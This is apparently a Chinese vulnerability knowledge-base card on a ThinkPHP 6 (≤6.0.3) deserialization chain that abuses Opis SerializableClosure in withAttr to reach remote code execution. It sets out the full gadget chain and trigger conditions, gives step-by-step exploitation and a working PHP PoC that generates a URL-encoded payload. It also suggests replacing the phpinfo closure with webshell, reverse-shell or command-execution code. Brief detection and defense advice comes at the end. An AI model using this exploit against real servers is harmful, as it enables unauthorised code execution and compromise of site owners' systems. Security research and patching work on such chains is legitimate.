---
id: web-php-deserialization-thinkphp6-opis-closure-withattr-callback-rce
title: ThinkPHP 6 <=6.0.3 withAttr 回调用 Opis\Closure SerializableClosure 执行任意闭包
type: scenario
domain: web
path: web/php/deserialization
technique: thinkphp6-opis-serializableclosure-withattr-arbitrary-closure
tags:
- php
- thinkphp
- deserialization
- pop-chain
- withattr
- opis-closure
- serializable-closure
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
affected_versions: ThinkPHP <=6.0.3（原文：topthink/framework 6.0.4 起移除 opis/closure 依赖）
verification:
  verified_by: verifier-V923
  verified_at: '2026-11-17T20:18:26+08:00'
  notes: 已对照原文与图片核对：完整链、PoC 与原文一致；原文 img/19 显示 getValue 的 json 分支还要求 withAttr 值为数组，已修正触发条件表述；原文 img/23（PoC2 之后）实际为 phpinfo 输出页面（Zend Extension Build API320180731），说明 SerializableClosure 变体有执行成功截图，confidence 由 medium 提升为 high；affected_versions 与原文『topthink/framework v6.0.3 后移除 opis/closure，链只能在 tp6.0.3 及以前』及 img/26/27 依赖截图一致；与既有 TP6 withAttr 卡差异成立（值类型/依赖/版本窗口不同）。未本地复测环境。
url: /docs/web/php/deserialization/web-php-deserialization-thinkphp6-opis-closure-withattr-callback-rce/
draft: false
kb_aliases:
- TP6 Opis 闭包反序列化
- ThinkPHP 6 SerializableClosure POP
- withAttr 固定参数绕过
- OPIS closure RCE
---

## 一句话结论

ThinkPHP 6 反序列化链末端 `getValue()` 会以 `$closure($value, $this->data)` 的固定双参形式调用 `withAttr` 里存的值；在依赖 opis/closure 的版本（topthink/framework ≤6.0.3）中，把 `withAttr` 的值换成 `\Opis\Closure\SerializableClosure` 对象后，反序列化得到的是可调用的闭包包装器，调用时执行事先打包进去的任意闭包体（如 phpinfo 或写 webshell 的代码），从而绕开“只能用恰好接受两个参数的函数名”的限制。

## 原理

- **调用点固定双参**：`Model` 的 `getValue()` 中，`if (isset($this->withAttr[$fieldName]))` 成立后走 `else` 分支：`$closure = $this->withAttr[$fieldName]; $value = $closure($value, $this->data);`。第一个实参是 `data` 中该字段的值，第二个是整个 `data` 数组，两者都由反序列化对象图控制；`$withAttr` 本身也是可控数组。
- **字符串函数名的局限**：`$closure(...)` 是 PHP 变量函数调用，这两个实参会原样传给目标函数。只有当函数签名能接受 `(混合类型, 数组)` 两个实参时才不报错——原文用 `system`（命令 + 引用型返回码，恰好两个参数）才打通；`phpinfo`、`eval`、`assert` 等签名不匹配的写法会被参数检查挡住，可用面很窄。
- **闭包对多余参数宽容**：PHP 用户自定义函数/闭包不强制实参个数，声明为无参的闭包被传入两个参数也不会报错（多余实参可通过 `func_get_args()` 读取）。因此只要能调用到一个闭包，固定双参就不再构成限制。
- **opis/closure 的桥**：`\Opis\Closure\SerializableClosure` 是可序列化的闭包包装对象。先 `\Opis\Closure\serialize($func)` 得到序列化串，`unserialize` 后得到包装器对象；`$wrapper(...)` 会触发其 `__invoke`，把实参转交给内部闭包执行。把该对象放入 `withAttr`，即可在 withAttr 调用点执行任意闭包体。
- **为什么是 ≤6.0.3**：原文核对依赖清单，topthink/framework 6.0.3 的 composer requires 仍包含 `opis/closure: ^3.1`，6.0.4 起移除；同时 think-orm 2.0.41 把直接回调改成先判断 `if ($closure instanceof \Closure)`（SerializableClosure 不是 `\Closure` 实例）。因此该变体的可用窗口是仍自带 opis/closure 的 ThinkPHP ≤6.0.3。
- **完整链形态**：`__destruct（lazySave=true）→ save → updateData → checkAllowFields → db 字符串拼接 → __toString → toJson → toArray → getAttr → getValue → withAttr 中的 SerializableClosure 执行`。前半段条件与 TP6 Model 链完全相同（data 非空、withEvent=false、exists=true、force=true、field/schema 为空、name 或 suffix 设为另一个 Pivot 实例以触发 `__toString`）。

## 触发条件

- ThinkPHP ≤6.0.3，且 vendor 中存在 opis/closure（框架自带该依赖的版本区间）；
- 存在可控 `unserialize` 入口，未限制 `allowed_classes`（需能实例化 `think\model\Pivot`、`Opis\Closure\SerializableClosure` 等类）；
- 注意 `getValue()` 中只有当字段同时在 `json` 列表且 `withAttr` 值为数组时才会改走 `getJsonValue`；本卡 `withAttr` 值为 SerializableClosure 对象，不会命中，为稳妥不将该字段列入 `json`；
- 前半链属性齐备：`lazySave=true`、`withEvent=false`、`exists=true`、`force=true`、`data` 非空、`field`/`schema` 为空、`name` 或 `suffix`/`table` 为会触发 `__toString` 的对象（如另一个 Pivot）。

## 利用步骤

1. 确认版本与依赖：framework ≤6.0.3，`vendor/opis/closure` 存在且可自动加载。
2. 准备闭包体：如 `function(){ phpinfo(); }`，用 `\Opis\Closure\serialize()` 生成序列化串，再 `unserialize()` 得到 SerializableClosure 对象。
3. 构造对象图：`data['k'] = ''`（任意值），`withAttr['k'] = $serializableClosure`；按前半链设置 `lazySave/exists/force = true`、`withEvent = false`、`suffix` 设为另一个 Pivot 实例（也可用 `name` 承载触发对象）。
4. `serialize` 外层对象并 `urlencode`，提交到 `unserialize` 入口；析构时外层 Pivot 走 save→db，字符串拼接触发内层 Pivot 的 `__toString`→`toArray`→`getAttr`→`getValue`，最终调用 SerializableClosure 执行闭包体。
5. 将闭包体替换为写文件/反弹/命令执行代码完成利用；闭包体不受固定双参限制。

## PoC

```php
<?php
namespace think\model\concern;

trait Attribute {
    private $data;
    private $withAttr;
}
trait ModelEvent {
    protected $withEvent;
}

namespace think;

abstract class Model {
    use model\concern\Attribute;
    use model\concern\ModelEvent;
    private $exists;
    private $force;
    private $lazySave;
    protected $suffix;

    function __construct($a = '') {
        // 闭包体可换成任意代码（phpinfo 仅为验证）
        $se = \Opis\Closure\serialize(function () { phpinfo(); });
        $this->exists = true;
        $this->force = true;
        $this->lazySave = true;
        $this->withEvent = false;
        $this->suffix = $a;
        $this->data = ['jiang' => ''];
        $this->withAttr = ['jiang' => unserialize($se)]; // SerializableClosure 对象
    }
}

namespace think\model;

use think\Model;

class Pivot extends Model {}

require 'closure/autoload.php'; // opis/closure autoload，需与 PoC 同级
echo urlencode(serialize(new Pivot(new Pivot())));
```

说明：闭包需先用 `\Opis\Closure\serialize()` 生成序列化串，并在构造时 `unserialize()` 还原为对象放入 `withAttr`，外层再统一 `serialize()` 生成最终 payload。

## 变体与关联

- 与 [[web-php-deserialization-thinkphp6-conversion-toarray-withattr-callback-rce]] 的差异：后者 `withAttr` 值是函数名字符串，受目标函数签名约束；本卡把值换成 SerializableClosure，闭包体任意、参数不敏感，且依赖 opis/closure 存在（≤6.0.3），触发条件与 PoC 明显不同。
- 与 [[web-php-deserialization-thinkphp6-0612-json-getjsonvalue-withattr-bypass]] 的差异：该卡是 6.0.12 上 `getValue` 增加 `instanceof \Closure` 检查后的 `json`/`getJsonValue` 旁路；本卡是更早版本用可序列化闭包对象规避参数限制，适用版本与修复点均不同，不能互相替代。
- 前半链构造条件见 [[web-php-deserialization-thinkphp6-model-destruct-tostring-chain]]。
- 通用 primitive：任何“以固定参数调用可控 callable”的 PHP 反序列化 gadget，都可评估用可序列化闭包包装器替代函数名字符串。

## 检测与防御

- 升级 framework 至 6.0.4+（移除 opis/closure 依赖），并升级 think-orm 至含 `instanceof \Closure` 检查的版本。
- `unserialize` 使用 `allowed_classes` 白名单，禁止 `think\*` 与 `Opis\Closure\*` 类；对用户可控输入签名/HMAC。
- WAF/日志检索序列化串中的 `Opis\Closure\SerializableClosure`、`think\model\Pivot`、`withAttr` 等特征。
- `disable_functions` 收敛命令执行与代码执行类函数。
